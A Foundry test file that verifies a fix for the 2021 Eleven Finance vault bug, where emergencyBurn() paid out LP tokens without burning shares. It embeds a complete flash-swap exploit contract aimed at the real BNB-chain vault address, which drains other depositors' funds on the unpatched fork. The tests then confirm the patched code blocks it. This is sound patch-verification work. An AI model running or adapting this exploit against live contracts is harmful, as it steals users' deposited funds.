// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Eleven Finance (June 2021) emergencyBurn() double redemption.
//
// The fix (patch/fix.diff): ElevenNeverSellVault.emergencyBurn() calls
// _burn(msg.sender, balan) before paying out balan LP, as withdraw() already does.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/ElevenNeverSellVault.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2021-06-Eleven_exp --match-path test/Eleven_patch.sol -vv

interface IBep20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IRouter {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256)
        external
        returns (uint256[] memory);
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256, uint256);
    function removeLiquidity(address, address, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256);
}

interface IVault {
    function deposit(uint256) external;
    function depositAll() external;
    function emergencyBurn() external;
    function withdraw(uint256) external;
    function withdrawAll() external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balance() external view returns (uint256);
    function insideChef() external view returns (uint256);
}

IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IBep20 constant CAKE_LP = IBep20(0x401479091d0F7b8AE437Ee8B054575cd33ea72Bd);
IBep20 constant NRV = IBep20(0x42F6f551ae042cBe50C739158b4f0CAC0Edb9096);
IBep20 constant BUSD = IBep20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
address constant APE_LP = 0x51e6D27FA57373d8d4C256231241053a70Cb1d93;
IVault constant VAULT = IVault(0x27DD6E51BF715cFc0e2fe96Af26fC9DED89e4BE8);

/// The DeFiHackLabs attack from test/Eleven_exp.sol (testExploit + pancakeCall + attack),
/// moved into its own contract so it can run against both versions. Same calls, same constants.
contract ElevenAttacker {
    constructor() {
        BUSD.approve(address(ROUTER), type(uint256).max);
        BUSD.approve(APE_LP, type(uint256).max);
        NRV.approve(address(ROUTER), type(uint256).max);
        CAKE_LP.approve(address(VAULT), type(uint256).max);
        CAKE_LP.approve(address(ROUTER), type(uint256).max);
    }

    function run() external {
        IPair(APE_LP).swap(0, 953_869_628_210_538_003_222_368, address(this), "Gimme da loot");
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path_1 = new address[](2);
        path_1[0] = address(BUSD);
        path_1[1] = address(NRV);
        address[] memory path_2 = new address[](2);
        path_2[0] = address(NRV);
        path_2[1] = address(BUSD);

        ROUTER.swapExactTokensForTokens(
            340_631_231_201_021_740_166_440, 474_378_756_062_092_796_179_091, path_1, address(this), block.timestamp + 500
        );
        ROUTER.addLiquidity(
            address(NRV),
            address(BUSD),
            474_378_756_062_092_796_179_091,
            366_962_025_372_860_720_681_305,
            474_378_756_062_092_796_179_091,
            366_962_025_372_860_720_681_305,
            address(this),
            block.timestamp + 500
        );
        VAULT.depositAll();
        VAULT.emergencyBurn();
        VAULT.withdrawAll();
        ROUTER.removeLiquidity(
            address(NRV),
            address(BUSD),
            823_030_594_158_097_624_422_918,
            449_328_228_768_287_545_012_441,
            347_583_855_261_065_794_904_977,
            address(this),
            block.timestamp + 500
        );
        ROUTER.swapExactTokensForTokens(
            948_757_512_124_185_592_358_179, 624_113_299_151_540_843_640_146, path_2, address(this), block.timestamp + 500
        );
        BUSD.transfer(APE_LP, 956_739_847_753_799_401_426_648);
    }
}

contract ElevenPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x27dd6e51bf715cfc0e2fe96af26fc9ded89e4be8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 8_530_973);
        vm.label(address(VAULT), "ElevenNeverSellVault");
        vm.label(address(CAKE_LP), "cake_LP");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original vault the attack nets ~647,573 BUSD, paid out of the
    /// vault's MasterMind stake (other depositors' LP).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 stakeBefore = VAULT.insideChef();
        uint256 supplyBefore = VAULT.totalSupply();
        ElevenAttacker attacker = new ElevenAttacker();
        attacker.run();
        uint256 profit = BUSD.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault LP stake before", stakeBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault LP stake after", VAULT.insideChef(), 18);
        assertGt(profit, 600_000 ether, "vulnerable vault should be drained");
        assertEq(VAULT.totalSupply(), supplyBefore, "share supply back where it started");
        assertLt(VAULT.insideChef() + 400_000 ether, stakeBefore, "depositors' LP left the MasterMind stake");
    }

    /// Patched: emergencyBurn() burns the shares, withdrawAll() pays nothing, and the
    /// attack's removeLiquidity of the doubled LP amount reverts. Nothing leaves the vault.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stakeBefore = VAULT.insideChef();
        uint256 vaultBalBefore = VAULT.balance();
        uint256 supplyBefore = VAULT.totalSupply();
        uint256 apeBusdBefore = BUSD.balanceOf(APE_LP);
        ElevenAttacker attacker = new ElevenAttacker();

        vm.expectRevert(bytes("ds-math-sub-underflow"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker BUSD", BUSD.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: vault LP under management", VAULT.balance(), 18);
        assertEq(BUSD.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(VAULT.insideChef(), stakeBefore, "MasterMind stake untouched");
        assertEq(VAULT.balance(), vaultBalBefore, "vault LP untouched");
        assertEq(VAULT.totalSupply(), supplyBefore, "share supply untouched");
        assertEq(BUSD.balanceOf(APE_LP), apeBusdBefore, "flash pair untouched");
    }

    /// Patched, the exploit's own sequence step by step: after emergencyBurn() the shares are
    /// gone, so withdrawAll() pays out nothing and the attacker holds exactly its deposit.
    function test_patched_emergencyBurnRedeemsOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;
        deal(address(CAKE_LP), alice, amount);
        uint256 stakeBefore = VAULT.insideChef();
        uint256 supplyBefore = VAULT.totalSupply();

        vm.startPrank(alice);
        CAKE_LP.approve(address(VAULT), type(uint256).max);
        VAULT.deposit(amount);
        assertEq(VAULT.balanceOf(alice), amount, "1:1 shares minted");
        assertEq(VAULT.insideChef(), stakeBefore + amount, "LP staked in MasterMind");

        VAULT.emergencyBurn();
        assertEq(CAKE_LP.balanceOf(alice), amount, "emergency exit returns the deposit");
        assertEq(VAULT.balanceOf(alice), 0, "and burns the shares");
        assertEq(VAULT.totalSupply(), supplyBefore, "supply back to before");

        VAULT.withdrawAll(); // nothing left to redeem
        vm.stopPrank();
        assertEq(CAKE_LP.balanceOf(alice), amount, "no second payout");
        assertEq(VAULT.insideChef(), stakeBefore, "other depositors' stake intact");
    }

    /// The normal deposit / withdraw path is unchanged by the patch.
    function test_patched_depositWithdrawStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 amount = 500 ether;
        deal(address(CAKE_LP), bob, amount);
        uint256 stakeBefore = VAULT.insideChef();

        vm.startPrank(bob);
        CAKE_LP.approve(address(VAULT), type(uint256).max);
        VAULT.deposit(amount);
        VAULT.withdraw(200 ether);
        assertEq(CAKE_LP.balanceOf(bob), 200 ether, "partial withdraw pays LP");
        assertEq(VAULT.balanceOf(bob), 300 ether, "and burns those shares");
        VAULT.withdrawAll();
        vm.stopPrank();
        assertEq(CAKE_LP.balanceOf(bob), amount, "full deposit returned");
        assertEq(VAULT.balanceOf(bob), 0);
        assertEq(VAULT.insideChef(), stakeBefore, "stake back to before");
    }
}
